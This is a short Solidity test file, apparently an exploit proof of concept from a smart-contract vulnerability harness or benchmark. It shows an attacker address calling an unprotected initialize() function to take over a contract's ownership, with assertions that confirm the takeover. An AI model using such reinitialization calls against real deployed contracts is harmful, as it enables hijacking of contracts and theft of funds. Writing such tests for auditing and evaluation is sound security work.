// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address ownerBefore = blueprint.owner();

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));

        assertTrue(ok, "initialize reverted; reinitialization blocked");
        assertEq(blueprint.owner(), attacker, "ownership not overwritten");
        assertTrue(ownerBefore != attacker, "attacker already owner");
    }
}
